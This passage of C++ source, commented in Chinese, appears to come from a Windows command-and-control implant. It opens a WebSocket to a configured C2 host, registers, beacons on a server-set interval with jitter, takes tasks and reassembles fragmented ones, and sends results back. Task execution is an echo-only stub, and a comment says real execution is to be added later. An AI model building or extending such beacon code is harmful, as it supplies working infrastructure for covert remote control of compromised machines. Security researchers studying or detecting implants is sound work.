    HINTERNET hRequest = nullptr;
    HINTERNET hWebSocket = nullptr;
};

enum class EndKind { None, Stop, MaxBeacons, Reconnect, Fatal };

struct ConnOutcome {
    EndKind kind = EndKind::None;
    int exit_code = 0;
    std::string code;
    std::string msg;
    bool round_ok = false;  // 是否至少完成过一轮 beacon + 等待窗口，用于清零连续失败计数
};

// D03 §5.2 的 task 分片重组缓冲（按 "sid|tid" 为键；仅支持 utf8 / b64，json 不允许分片）。
struct ReasmState {
    std::string type;
    std::string enc;
    std::string tid;
    int total = 0;
    int got = 0;
    long long bytes = 0;
    std::chrono::steady_clock::time_point started;
    std::map<int, std::string> parts;  // seq -> 已解码的载荷字节
};

struct HandshakeResult {
    bool ok = false;
    bool fatal = false;
    int exit_code = 0;
    std::string code;
    std::string msg;
    DWORD winerr = 0;
};

// 建立 HTTPS 连接并完成 WebSocket 升级（D04 §10.2 握手）：
//   GET <URI>/ws（HTTP/1.1） + Upgrade: websocket + Connection: Upgrade
//   + Sec-WebSocket-Key（16 字节随机数 Base64） + Sec-WebSocket-Version: 13
//   + Authorization: Bearer <AUTH_TOKEN>（header 模式）
// 说明：设置 WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET 后，WinHTTP 栈在 WinHttpSendRequest 时自动补齐上述
// WebSocket 握手头并计算 Sec-WebSocket-Accept 校验；本卡不手动添加 Upgrade/Connection/Sec-WebSocket-*，
// 只额外附加 Authorization。失败时负责关闭已创建的 connect/request 句柄。
bool connect_and_upgrade(HINTERNET hSession, const Config& cfg, Conn& c, HandshakeResult& hr) {
    const auto t0 = now_steady();
    auto drop = [&]() {
        if (c.hRequest) {
            WinHttpCloseHandle(c.hRequest);
            c.hRequest = nullptr;
        }
        if (c.hConnect) {
            WinHttpCloseHandle(c.hConnect);
            c.hConnect = nullptr;
        }
    };
    auto fail = [&](bool fatal_, int ec, const std::string& code, const std::string& msg, const char* event, DWORD we) {
        hr.ok = false;
        hr.fatal = fatal_;
        hr.exit_code = ec;
        hr.code = code;
        hr.msg = msg;
        hr.winerr = we;
        log_event(fatal_ ? "ERROR" : "WARN", event, ec, msg, code, cfg.session_id, "", -1, ms_since(t0));
        return false;
    };
    const std::wstring whost = utf8_to_wide(cfg.c2_host);
    const std::wstring wpath = utf8_to_wide(cfg.ws_path);
    c.hConnect = WinHttpConnect(hSession, whost.c_str(), static_cast<INTERNET_PORT>(cfg.c2_port), 0);
    if (!c.hConnect) {
        const DWORD e = GetLastError();
        return fail(false, 2, "E_NET", "WinHttpConnect failed: " + winhttp_err(e), "handshake.fail", e);
    }
    // WINHTTP_FLAG_SECURE：D04 服务端只提供 HTTPS；GET 方法 + /ws 路径只支持 HTTP/1.1 Upgrade
    c.hRequest = WinHttpOpenRequest(c.hConnect, L"GET", wpath.c_str(), nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                    WINHTTP_FLAG_SECURE);
    if (!c.hRequest) {
        const DWORD e = GetLastError();
        drop();
        return fail(false, 2, "E_NET", "WinHttpOpenRequest failed: " + winhttp_err(e), "handshake.fail", e);
    }
    // 1) 标记为 WebSocket 升级请求（无参数：lpBuffer=NULL、dwBufferLength=0；必须在 SendRequest 之前）
    if (!WinHttpSetOption(c.hRequest, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, nullptr, 0)) {
        const DWORD e = GetLastError();
        drop();
        return fail(false, 2, "E_NET", "WinHttpSetOption(WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET) failed: " + winhttp_err(e),
                    "handshake.fail", e);
    }
    // 2) 鉴权方式一：握手请求头带 Authorization: Bearer <AUTH_TOKEN>（令牌不写日志）
    if (cfg.auth_mode == "header") {
        const std::wstring hdr = L"Authorization: Bearer " + utf8_to_wide(cfg.auth_token);
        if (!WinHttpAddRequestHeaders(c.hRequest, hdr.c_str(), static_cast<DWORD>(-1L),
                                      WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE)) {
            const DWORD e = GetLastError();
            drop();
            return fail(true, 1, "E_ARG", "WinHttpAddRequestHeaders(Authorization) failed: " + winhttp_err(e), "handshake.fail", e);
        }
    }
    // 3) 发送升级请求（无请求体；缓冲参数用 WINHTTP_NO_ADDITIONAL_HEADERS / WINHTTP_NO_REQUEST_DATA）
    if (!WinHttpSendRequest(c.hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        const DWORD e = GetLastError();
        drop();
        if (e == ERROR_WINHTTP_SECURE_FAILURE) {
            return fail(true, 3, "E_VERIFY", "TLS certificate or handshake verification failed: " + winhttp_err(e),
                        "handshake.fail", e);
        }
        if (e == ERROR_WINHTTP_LOGIN_FAILURE) {
            return fail(true, 4, "E_PERM", "proxy 407 authentication required: " + winhttp_err(e), "handshake.fail", e);
        }
        if (e == ERROR_WINHTTP_TIMEOUT) {
            return fail(false, 2, "E_TIMEOUT", "SendRequest timed out: " + winhttp_err(e), "handshake.fail", e);
        }
        return fail(false, 2, "E_NET", "WinHttpSendRequest failed: " + winhttp_err(e), "handshake.fail", e);
    }
    // 4) 读取 HTTP 响应头
    if (!WinHttpReceiveResponse(c.hRequest, nullptr)) {
        const DWORD e = GetLastError();
        drop();
        if (e == ERROR_WINHTTP_SECURE_FAILURE) {
            return fail(true, 3, "E_VERIFY", "TLS certificate or handshake verification failed: " + winhttp_err(e),
                        "handshake.fail", e);
        }
        if (e == ERROR_WINHTTP_LOGIN_FAILURE) {
            return fail(true, 4, "E_PERM", "proxy 407 authentication required: " + winhttp_err(e), "handshake.fail", e);
        }
        if (e == ERROR_WINHTTP_TIMEOUT) {
            return fail(false, 2, "E_TIMEOUT", "ReceiveResponse timed out: " + winhttp_err(e), "handshake.fail", e);
        }
        return fail(false, 2, "E_NET", "WinHttpReceiveResponse failed: " + winhttp_err(e), "handshake.fail", e);
    }
    // 5) 查询 HTTP 状态码：只有 101 才算升级成功，其它状态码表示握手未完成
    DWORD status = 0;
    DWORD status_sz = sizeof(status);
    if (!WinHttpQueryHeaders(c.hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX,
                             &status, &status_sz, WINHTTP_NO_HEADER_INDEX)) {
        const DWORD e = GetLastError();
        drop();
        return fail(false, 2, "E_NET", "WinHttpQueryHeaders(status) failed: " + winhttp_err(e), "handshake.fail", e);
    }
    if (status != 101) {
        // 握手被拒：尝试读取 D04 的 error 信封（最多 64 KiB），再按 HTTP 状态码兜底分类
        std::string body;
        char buf[4096];
        DWORD n = 0;
        while (body.size() < 65536 && WinHttpReadData(c.hRequest, buf, sizeof(buf), &n) && n > 0) body.append(buf, n);
        std::string scode;
        std::string sdesc;
        Envelope env;
        ErrInfo ei;
        if (!body.empty() && parse_envelope(body, env, ei) && env.type == "error") {
            scode = env.err;
            if (env.data && env.data->type == Json::STR) sdesc = printable_ascii(env.data->s, 120);
        }
        bool fatal_ = true;
        int ec = 2;
        std::string code;
        std::string msg = "handshake rejected: HTTP " + std::to_string(status);
        if (status == 401) {
            ec = 4;
            code = (scode == "E_PERM") ? "E_PERM" : "E_AUTH";  // 401 在 D04 中对应 E_AUTH / E_PERM（rc=4）
        } else if (status == 403) {
            ec = 4;
            code = "E_PERM";
        } else if (status == 404) {
            ec = 1;
            code = "E_NOT_FOUND";
        } else if (status == 407) {
            ec = 4;
            code = "E_PERM";
            msg = "handshake rejected: proxy 407 authentication required";
        } else if (status == 429) {
            fatal_ = false;
            ec = 2;
            code = "E_RATE_LIMIT";
        } else if (status >= 500) {
            fatal_ = false;
            ec = 2;
            code = scode.empty() ? "E_INTERNAL" : scode;
        } else {
            // 其它 4xx：有 error 信封则按其短码分类，否则按校验失败兜底
            const int cat = short_code_rc(scode);
            code = (cat >= 0) ? scode : "E_VERIFY";
            ec = (cat >= 0) ? cat : 3;
        }
        if (!sdesc.empty()) msg += "; server: " + sdesc;
        drop();
        return fail(fatal_, ec, code, msg, "handshake.rejected", 0);
    }
    // 6) 仅在 101 时完成升级：返回新的 WebSocket 句柄；之后请求句柄可关闭，连接由 WebSocket 句柄持有
    c.hWebSocket = WinHttpWebSocketCompleteUpgrade(c.hRequest, 0);
    if (!c.hWebSocket) {
        const DWORD e = GetLastError();
        drop();
        if (e == ERROR_WINHTTP_SECURE_FAILURE) {
            return fail(true, 3, "E_VERIFY", "WinHttpWebSocketCompleteUpgrade TLS failure: " + winhttp_err(e),
                        "handshake.fail", e);
        }
        return fail(false, 2, "E_NET", "WinHttpWebSocketCompleteUpgrade failed: " + winhttp_err(e), "handshake.fail", e);
    }
    WinHttpCloseHandle(c.hRequest);
    c.hRequest = nullptr;
    // 7) 协议层 keep-alive：让栈按间隔发送保活包；值小于 15000 会返回 ERROR_INVALID_PARAMETER
    DWORD ka_ms = kKeepAliveMs;
    if (!WinHttpSetOption(c.hWebSocket, WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL, &ka_ms, sizeof(ka_ms))) {
        log_event("WARN", "ws.keepalive_option", 0,
                  "WinHttpSetOption(WINHTTP_OPTION_WEB_SOCKET_KEEPALIVE_INTERVAL) failed: " + winhttp_err(GetLastError()), "",
                  cfg.session_id);
    }
    hr.ok = true;
    log_event("INFO", "handshake.ok", 0,
              "WebSocket upgrade complete: path=" + cfg.ws_path + " auth_mode=" + cfg.auth_mode +
                  " send_encoding=" + cfg.frame_encoding + " keepalive_ms=" + std::to_string(ka_ms),
              "", cfg.session_id, "", -1, ms_since(t0));
    return true;
}

// 单连接生命周期：升级 -> register -> 发送 beacon / 收 task / 回 result / 收 ack -> 关闭。
void run_connection(HINTERNET hSession, Config& cfg, int& beacons_done, std::atomic<uint32_t>& rx_limit, ConnOutcome& out) {
    out = ConnOutcome();
    Conn c;
    HandshakeResult hr;
    if (!connect_and_upgrade(hSession, cfg, c, hr)) {
        out.kind = hr.fatal ? EndKind::Fatal : EndKind::Reconnect;
        out.exit_code = hr.exit_code;
        out.code = hr.code;
        out.msg = hr.msg;
        return;
    }

    RxState rx;
    std::thread th(ws_receiver, c.hWebSocket, &rx_limit, &rx);
    bool ws_closed_by_main = false;  // 主线程已主动调用 WinHttpWebSocketClose（协议错误/超限）

    // 结束本连接：先发/回 Close 帧完成关闭握手（WinHttpWebSocketClose 不释放句柄），
    // 再 join 接收线程，最后 WinHttpCloseHandle 关闭 WebSocket 与连接句柄。
    auto cleanup = [&]() {
        if (c.hWebSocket && !ws_closed_by_main) {
            const DWORD ce = WinHttpWebSocketClose(c.hWebSocket, WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, nullptr, 0);
            if (ce != NO_ERROR) {
                log_event("WARN", "ws.close_failed", 0, "WinHttpWebSocketClose failed: " + winhttp_err(ce), "", cfg.session_id);
            }
        }
        if (th.joinable()) th.join();
        if (c.hWebSocket) {
            WinHttpCloseHandle(c.hWebSocket);
            c.hWebSocket = nullptr;
        }
        if (c.hConnect) {
            WinHttpCloseHandle(c.hConnect);
            c.hConnect = nullptr;
        }
    };

    // 连接级结束状态：stop_conn 置位后退出会话循环
    bool stop_conn = false;
    bool is_fatal = false;
    int end_exit = 2;
    std::string end_code = "E_NET";
    std::string end_msg;
    bool round_ok = false;
    auto end_reconnect = [&](int ec, const std::string& code, const std::string& msg) {
        if (stop_conn) return;
        stop_conn = true;
        is_fatal = false;
        end_exit = ec;
        end_code = code;
        end_msg = msg;
    };
    auto end_fatal = [&](int ec, const std::string& code, const std::string& msg) {
        stop_conn = true;
        is_fatal = true;
        end_exit = ec;
        end_code = code;
        end_msg = msg;
    };

    // 根据接收线程的终止原因归类（对端 Close 帧 / 本地主动 Close / 接收错误）
    auto classify_end = [&]() {
        bool peer_close = false;
        bool overflow = false;
        USHORT overflow_code = 0;
        uint16_t close_code = 0;
        std::string reason;
        DWORD werr = 0;
        {
            std::lock_guard<std::mutex> lk(rx.m);
            peer_close = rx.peer_close;
            overflow = rx.overflow;
            overflow_code = rx.overflow_code;
            close_code = rx.close_code;
            reason = rx.close_reason;
            werr = rx.winerr;
        }
        if (peer_close) {
            const CloseMapping m = map_close_code(close_code);
            std::string msg = m.msg;
            if (!reason.empty()) msg += "; reason: " + printable_ascii(reason, 100);
            log_event(m.level, "close.received", m.rc, msg, m.code, cfg.session_id);
            if (m.fatal) {
                end_fatal(4, m.code, msg);
            } else {
                end_reconnect(m.exit_code, m.code, msg);
            }
            return;
        }
        if (overflow) {
            const CloseMapping m = map_close_code(overflow_code);
            log_event("WARN", "close.sent", m.rc, "local close with code " + std::to_string(overflow_code) + ": " + m.msg, m.code,
                      cfg.session_id);
            end_reconnect(m.exit_code, m.code, m.msg);
            return;
        }
        if (werr == ERROR_WINHTTP_OPERATION_CANCELLED) {
            // 本地调用 Close 取消了挂起的 Receive；属于预期路径，按重连处理
            end_reconnect(2, "E_NET", "receive cancelled by local close");
            return;
        }
        int rc = 2;
        std::string code = "E_NET";
        if (werr == ERROR_WINHTTP_TIMEOUT) code = "E_TIMEOUT";
        else if (werr == ERROR_WINHTTP_INVALID_SERVER_RESPONSE) {
            rc = 3;
            code = "E_FRAME";
        } else if (werr == ERROR_WINHTTP_SECURE_FAILURE) {
            rc = 3;
            code = "E_VERIFY";
        }
        const std::string msg = "WinHttpWebSocketReceive failed: " + winhttp_err(werr);
        log_event(rc >= 3 ? "ERROR" : "WARN", "ws.recv_fail", rc, msg, code, cfg.session_id);
        end_reconnect(rc, code, msg);
    };

    do {
        // ---------------- 1) 首帧 register（固定文本帧；D04 §10.2 要求注册走独立 JSON 对象）----------------
        {
            const std::string reg = build_register_json(cfg);
            const DWORD se = ws_send_message(c.hWebSocket, true, reg.data(), reg.size());
            if (se != NO_ERROR) {
                log_event("WARN", "register.send_fail", 2, "register send failed: " + winhttp_err(se), "E_NET", cfg.session_id);
                out.kind = EndKind::Reconnect;
                out.exit_code = 2;
                out.code = (se == ERROR_WINHTTP_TIMEOUT) ? "E_TIMEOUT" : "E_NET";
                out.msg = "register send failed";
                break;
            }
            log_event("INFO", "register.sent", 0, "first frame register sent", "", cfg.session_id, "", static_cast<long long>(reg.size()));
        }
        bool registered = false;
        {
            const auto deadline = now_steady() + std::chrono::milliseconds(kRegisterTimeoutMs);
            for (;;) {
                Incoming in;
                const WaitR wr = wait_incoming(rx, deadline, in);
                if (wr == WaitR::Timeout) {
                    // D04：首帧 register 须在 10 秒内完成，超时按 E_TIMEOUT 重连
                    log_event("WARN", "register.timeout", 2, "no register response within 10s", "E_TIMEOUT", cfg.session_id);
                    out.kind = EndKind::Reconnect;
                    out.exit_code = 2;
                    out.code = "E_TIMEOUT";
                    out.msg = "register timeout";
                    break;
                }
                if (wr == WaitR::Stop) {
                    out.kind = EndKind::Stop;
                    out.msg = "stopped by console signal";
                    break;
                }
                if (wr == WaitR::Ended) {
                    classify_end();
                    out.kind = is_fatal ? EndKind::Fatal : EndKind::Reconnect;
                    out.exit_code = end_exit;
                    out.code = end_code;
                    out.msg = end_msg;
                    break;
                }
                if (!in.is_text) {
                    log_event("WARN", "register.unexpected", 0, "binary message during registration ignored", "", cfg.session_id);
                    continue;
                }
                Json j;
                std::string jerr;
                if (!parse_json_object_strict(in.payload, j, jerr)) {
                    log_event("WARN", "register.bad_json", 3, "register phase message is not valid JSON: " + jerr, "E_JSON", cfg.session_id);
                    continue;
                }
                const Json* jt = j.find("type");
                if (jt && jt->type == Json::STR) {
                    // 注册阶段收到 error 信封（如首帧 register 令牌无效，D04：回 error 后以 1008 关闭）
                    Envelope env;
                    ErrInfo ei;
                    if (parse_envelope(in.payload, env, ei) && env.type == "error") {
                        std::string desc = (env.data && env.data->type == Json::STR) ? printable_ascii(env.data->s, 120) : "";
                        log_event("ERROR", "register.rejected", env.rc, "server error envelope during register: " + desc, env.err,
                                  cfg.session_id, env.tid, static_cast<long long>(in.payload.size()));
                        if (env.rc == 4) {
                            out.kind = EndKind::Fatal;
                            out.exit_code = 4;
                            out.code = env.err;
                            out.msg = "register rejected: " + env.err;
                        } else {
                            out.kind = EndKind::Reconnect;
                            out.exit_code = 2;
                            out.code = env.err;
                            out.msg = "register rejected: " + env.err;
                        }
                        break;
                    }
                    continue;  // 注册前不应出现其它信封，忽略
                }
                std::string why;
                if (!apply_register_response(j, cfg, rx_limit, why)) {
                    log_event("ERROR", "register.invalid", 3, "invalid register response: " + why, "E_VERIFY", cfg.session_id);
                    out.kind = EndKind::Fatal;
                    out.exit_code = 3;
                    out.code = "E_VERIFY";
                    out.msg = "invalid register response";
                    break;
                }
                registered = true;
                log_event("INFO", "register.ok", 0,
                          "registered: interval=" + std::to_string(cfg.beacon_interval) + " jitter=" + std::to_string(cfg.jitter) +
                              " max_frame=" + std::to_string(cfg.max_frame),
                          "", cfg.session_id);
                break;
            }
        }
        if (!registered) break;

        // ---------------- 2) 会话循环：beacon -> 等待 task/ack/error -> 结果回传 -> 休眠 ----------------
        std::map<std::string, std::string> completed;  // tid -> 已发送的 result 信封（重复 task 幂等重发）
        std::set<std::string> pending;                 // 已发 result、等待 ack 的 tid
        std::string bin_buf;                           // 二进制消息流缓冲（D03 §2.2：半帧保留到后续消息）
        std::map<std::string, ReasmState> reasm;
        bool have_last_rc = false;
        int last_rc = 0;
        unsigned long long extra_sleep_ms = 0;

        auto do_send_env = [&](const std::string& env_json, const char* what) -> bool {
            if (env_json.size() > cfg.max_frame) {
                log_event("ERROR", "frame.too_large", 3, std::string(what) + " envelope exceeds max_frame", "E_FRAME", cfg.session_id);
                end_fatal(3, "E_FRAME", "outgoing envelope exceeds max_frame");
                return false;
            }
            const SendOut sr = send_envelope(c.hWebSocket, cfg, env_json);
            if (!sr.ok) {
                const char* code = (sr.winerr == ERROR_WINHTTP_TIMEOUT) ? "E_TIMEOUT" : "E_NET";
                const std::string msg = std::string(what) + " send failed: " + winhttp_err(sr.winerr);
                log_event("WARN", "ws.send_fail", 2, msg, code, cfg.session_id);
                end_reconnect(2, code, msg);
                return false;
            }
            return true;
        };

        auto send_error_env = [&](const std::string& tid, const std::string& code, int rc, const std::string& text) {
            const std::string envs = build_error_envelope(cfg, tid, code, rc, text);
            do_send_env(envs, "error");
        };

        auto deliver_task = [&](const Json& task_obj, const std::string& tid) {
            TaskSpec ts;
            std::string why;
            if (!parse_task_object(task_obj, ts, why)) {
                log_event("WARN", "task.invalid", 1, "drop task: " + why, "E_ARG: " + why, cfg.session_id, tid);
                send_error_env(tid, "E_ARG", 1, why);
                return;
            }
            auto it = completed.find(tid);
            if (it != completed.end()) {
                // D04 幂等：同一 task 重投时不重复执行，重发已保存的 result 信封
                log_event("INFO", "task.duplicate", 0, "task already completed; resend stored result", "", cfg.session_id, tid);
                do_send_env(it->second, "result");
                return;
            }
            int rrc = 0;
            std::string rerr = "E_OK";
            std::string out_text;
            if (ts.command == "echo") {
                for (size_t k = 0; k < ts.args.size(); ++k) {
                    if (k) out_text.push_back(' ');
                    out_text += ts.args[k];
                }
            } else {
                // 任务执行是占位骨架：只实现 echo，其余命令返回参数错误（真正执行由 R-C2X-130 接入）
                rrc = 1;
                rerr = "E_ARG";
                out_text = "echo-only skeleton: unsupported command";
            }
            const std::string res = build_result_envelope(cfg, tid, rrc, rerr, out_text);
            if (!do_send_env(res, "result")) return;
            if (completed.size() >= 256) completed.erase(completed.begin());
            completed[tid] = res;
            pending.insert(tid);
            have_last_rc = true;
            last_rc = rrc;
            log_event("INFO", "task.handled", 0, "task handled by echo skeleton: command=" + printable_ascii(ts.command, 64), "",
                      cfg.session_id, tid, static_cast<long long>(res.size()));
        };

        // D03 §5.2 分片重组：按 (sid, tid) 建缓冲；收齐 seq 0..total-1 后按 seq 升序拼接。
        // 仅 task 走这里；enc=json 且 total>1 已在 parse_envelope 按 E_FRAG 拒绝。
        auto reasm_feed = [&](const Envelope& env) {
            const auto now = now_steady();
            for (auto it = reasm.begin(); it != reasm.end();) {
                if (now - it->second.started > std::chrono::seconds(kReasmTimeoutSec)) {
                    log_event("WARN", "reasm.timeout", 2, "reassembly timeout (120s); buffer dropped", "E_TIMEOUT", cfg.session_id,
                              it->second.tid);
                    it = reasm.erase(it);
                } else {
                    ++it;
                }
            }
            const std::string key = env.sid + "|" + env.tid;
            auto it = reasm.find(key);
            if (it == reasm.end()) {
                ReasmState st;
                st.type = env.type;
                st.enc = env.enc;
                st.total = env.total;
                st.tid = env.tid;
                st.started = now;
                it = reasm.emplace(key, std::move(st)).first;
            } else if (it->second.type != env.type || it->second.enc != env.enc || it->second.total != env.total) {
                log_event("WARN", "reasm.conflict", 3, "fragment header mismatch; buffer dropped", "E_FRAG: header conflict",
                          cfg.session_id, env.tid);
                reasm.erase(it);
                send_error_env(env.tid, "E_FRAG", 3, "fragment header mismatch");
                return;
            }
            std::string frag;
            if (env.enc == "utf8") {
                frag = env.data->s;
            } else if (!b64_decode_strict(env.data->s, frag)) {
                log_event("WARN", "reasm.b64", 3, "invalid base64 fragment; buffer dropped", "E_VERIFY: invalid base64",
                          cfg.session_id, env.tid);
                reasm.erase(it);
                send_error_env(env.tid, "E_VERIFY", 3, "invalid base64 fragment");
                return;
            }
            ReasmState& st = it->second;
            if (st.bytes + static_cast<long long>(frag.size()) > kMaxReasmBytes) {
                log_event("WARN", "reasm.overflow", 3, "reassembled payload exceeds 64 MiB; buffer dropped",
                          "E_FRAG: total payload > 64 MiB", cfg.session_id, env.tid);
                reasm.erase(it);
                send_error_env(env.tid, "E_FRAG", 3, "reassembled payload exceeds 64 MiB");
                return;
            }
            auto ex = st.parts.find(env.seq);
            if (ex != st.parts.end()) {
                if (ex->second == frag) return;  // 相同内容的重复 seq：幂等重传，忽略
                log_event("WARN", "reasm.conflict", 3, "duplicate seq with different payload; buffer dropped",
                          "E_FRAG: duplicate seq conflict", cfg.session_id, env.tid);
                reasm.erase(it);
                send_error_env(env.tid, "E_FRAG", 3, "duplicate seq conflict");
                return;
            }
            st.bytes += static_cast<long long>(frag.size());
            st.parts.emplace(env.seq, std::move(frag));
            st.got += 1;
            if (st.got < st.total) return;
            std::string payload;
            payload.reserve(static_cast<size_t>(st.bytes));
            for (const auto& kv : st.parts) payload += kv.second;  // std::map 按 seq 升序
            const std::string tid = env.tid;
            reasm.erase(it);
            Json task_obj;
            std::string why;
            if (!parse_json_object_strict(payload, task_obj, why)) {
                log_event("WARN", "task.invalid", 1, "reassembled task is not a JSON object: " + why, "E_ARG: " + why,
                          cfg.session_id, tid);
                send_error_env(tid, "E_ARG", 1, "reassembled task is not a JSON object");
                return;
            }
            deliver_task(task_obj, tid);
        };

        auto handle_envelope = [&](const std::string& payload) {
            Envelope env;
            ErrInfo ei;
            if (!parse_envelope(payload, env, ei)) {
                log_event("WARN", "envelope.invalid", ei.rc, "drop invalid envelope: " + ei.why, ei.code + ": " + ei.why,
                          cfg.session_id);
                return;
            }
            if (!env.sid.empty() && env.sid != cfg.session_id) {
                log_event("WARN", "envelope.foreign_sid", 4, "drop envelope with foreign sid", "E_AUTH: sid mismatch", env.sid,
                          env.tid);
                return;
            }
            if (env.type == "task") {
                if (env.sid.empty()) {
                    log_event("WARN", "task.invalid", 1, "drop task with empty sid", "E_ARG", cfg.session_id, env.tid);
                    return;
                }
                if (env.total > 1) {
                    reasm_feed(env);
                    return;
                }
                Json task_obj;
                std::string why;
                bool ok = false;
                if (env.enc == "json") {
                    if (env.data->type == Json::OBJ) {
                        task_obj = *env.data;
                        ok = true;
                    } else {
                        why = "task data must be an object";
                    }
                } else {
                    std::string bytes;
                    if (env.enc == "utf8") {
                        bytes = env.data->s;
                    } else if (!b64_decode_strict(env.data->s, bytes)) {
                        why = "task data is not valid base64";
                    }
                    if (why.empty()) ok = parse_json_object_strict(bytes, task_obj, why);
                }
                if (!ok) {
                    log_event("WARN", "task.invalid", 1, "drop task: " + why, "E_ARG: " + why, cfg.session_id, env.tid);
                    send_error_env(env.tid, "E_ARG", 1, why);
                    return;
                }
                deliver_task(task_obj, env.tid);
                return;
            }
            if (env.type == "ack") {
                if (!env.data || env.data->type != Json::OBJ) {
                    log_event("WARN", "ack.invalid", 0, "ack data is not an object", "", cfg.session_id, env.tid);
                    return;
                }
                const Json* jrecv = env.data->find("received");
                const Json* jstate = env.data->find("task_state");
                const Json* jchunks = env.data->find("received_chunks");
                if (jrecv && jrecv->type == Json::BOOL && jrecv->b) {
                    const std::string s1 = (jstate && jstate->type == Json::STR) ? printable_ascii(jstate->s, 32) : std::string("unknown");
                    pending.erase(env.tid);
                    log_event("INFO", "result.ok", 0, "result acknowledged: task_state=" + s1, "", cfg.session_id, env.tid,
                              static_cast<long long>(payload.size()));
                } else if (jchunks && jchunks->type == Json::NUM && jchunks->is_int) {
                    // 本卡 result 固定单分片，202 风格的未收齐 ack 只作提示
                    log_event("INFO", "result.partial", 0, "result partially received: chunks=" + std::to_string(jchunks->i), "",
                              cfg.session_id, env.tid, static_cast<long long>(payload.size()));
                } else {
                    log_event("WARN", "ack.invalid", 0, "ack missing received/received_chunks", "", cfg.session_id, env.tid);
                }
                return;
            }
            if (env.type == "error") {
                const std::string desc = (env.data && env.data->type == Json::STR) ? printable_ascii(env.data->s, 120) : "";
                log_event(env.rc >= 3 ? "ERROR" : "WARN", "server.error", env.rc, "server error envelope: " + desc, env.err,
                          env.sid.empty() ? cfg.session_id : env.sid, env.tid, static_cast<long long>(payload.size()));
                if (env.err == "E_AUTH" || env.err == "E_PERM") {
                    end_fatal(4, env.err, "server rejected session: " + env.err);
                    return;
                }
                if (env.err == "E_RATE_LIMIT") {
                    // 被限流：下一次 beacon 前额外等待一个 <BEACON_INTERVAL>（D04 §4.4 / §10.2）
                    extra_sleep_ms = static_cast<unsigned long long>(cfg.beacon_interval) * 1000ULL;
                }
                return;
            }
            log_event("DEBUG", "envelope.unexpected", 0, "ignore envelope type " + printable_ascii(env.type, 32), "", cfg.session_id,
                      env.tid);
        };

        // 二进制消息 = 长度前缀帧流（D03 §2.2 / §4.2）：一条消息可含多帧或半帧，按 4 字节大端 N 循环切分。
        auto handle_binary_message = [&](const std::string& msg) {
            bin_buf.append(msg);
            for (;;) {
                if (bin_buf.size() < 4) return;  // 长度前缀不足：保留已收字节继续等
                const unsigned char* p = reinterpret_cast<const unsigned char*>(bin_buf.data());
                const uint32_t n = (static_cast<uint32_t>(p[0]) << 24) | (static_cast<uint32_t>(p[1]) << 16) |
                                   (static_cast<uint32_t>(p[2]) << 8) | static_cast<uint32_t>(p[3]);
                if (n == 0) {
                    // N=0：D03 流式通道空帧按 E_FRAME 断开；D04 二进制长度前缀非法对应关闭码 1002
                    log_event("ERROR", "frame.invalid", 3, "length prefix N=0 in binary message", "E_FRAME", cfg.session_id);
                    ws_closed_by_main = true;
                    WinHttpWebSocketClose(c.hWebSocket, WINHTTP_WEB_SOCKET_PROTOCOL_ERROR_CLOSE_STATUS, nullptr, 0);
                    end_reconnect(3, "E_FRAME", "length prefix N=0");
                    return;
                }
                if (n > cfg.max_frame) {
                    // 超过 <MAX_FRAME>：D04 单条消息过大以 1009 关闭并记 E_FRAME
                    log_event("ERROR", "frame.invalid", 3, "length prefix N exceeds max_frame", "E_FRAME", cfg.session_id);
                    ws_closed_by_main = true;
                    WinHttpWebSocketClose(c.hWebSocket, WINHTTP_WEB_SOCKET_MESSAGE_TOO_BIG_CLOSE_STATUS, nullptr, 0);
                    end_reconnect(3, "E_FRAME", "length prefix N exceeds max_frame");
                    return;
                }
                if (bin_buf.size() < 4 + static_cast<size_t>(n)) return;  // 半帧：保留继续等后续消息
                const std::string payload = bin_buf.substr(4, n);
                bin_buf.erase(0, 4 + static_cast<size_t>(n));
                handle_envelope(payload);
                if (stop_conn) return;
            }
        };

        for (;;) {
            if (g_stop) {
                out.kind = EndKind::Stop;
                out.msg = "stopped by console signal";
                break;
            }
            if (cfg.max_beacons > 0 && beacons_done >= cfg.max_beacons) {
                out.kind = EndKind::MaxBeacons;
                out.msg = "max beacons reached";
                break;
            }
            if (stop_conn) break;
            // 发送 beacon 前先看接收线程是否已结束（对端 Close 或连接重置）
            {
                bool ended = false;
                {
                    std::lock_guard<std::mutex> lk(rx.m);
                    ended = rx.done && rx.text.empty() && rx.bin.empty();
                }
                if (ended) {
                    classify_end();
                    break;
                }
            }
            // ---- 发送 beacon 信封（等价 /poll；有任务时服务端回 task，无任务时不发任何帧，本地按窗口计时）----
            const auto round_start = now_steady();
            const std::string beacon = build_beacon_envelope(cfg, have_last_rc, last_rc);
            const SendOut bs = send_envelope(c.hWebSocket, cfg, beacon);
            if (!bs.ok) {
                const char* code = (bs.winerr == ERROR_WINHTTP_TIMEOUT) ? "E_TIMEOUT" : "E_NET";
                const std::string msg = "beacon send failed: " + winhttp_err(bs.winerr);
                log_event("WARN", "beacon.send_fail", 2, msg, code, cfg.session_id);
                out.kind = EndKind::Reconnect;
                out.exit_code = 2;
                out.code = code;
                out.msg = msg;
                break;
            }
            beacons_done++;
            log_event("INFO", "beacon.sent", 0, "beacon sent", "", cfg.session_id, "", static_cast<long long>(bs.wire_bytes));

            // ---- 等待窗口：截止时间前处理到达的 task / ack / error ----
            const auto deadline = now_steady() + std::chrono::milliseconds(cfg.recv_wait_ms);
            for (;;) {
                Incoming in;
                const WaitR wr = wait_incoming(rx, deadline, in);
                if (wr == WaitR::Timeout) break;  // 本轮无任务（等价 204），正常进入休眠
                if (wr == WaitR::Stop) {
                    out.kind = EndKind::Stop;
                    out.msg = "stopped by console signal";
                    stop_conn = true;
                    break;
                }
                if (wr == WaitR::Ended) {
                    classify_end();
                    break;
                }
                if (in.is_text) {
                    handle_envelope(in.payload);
                } else {
                    handle_binary_message(in.payload);
                }
                if (stop_conn) break;
            }
            if (stop_conn) break;

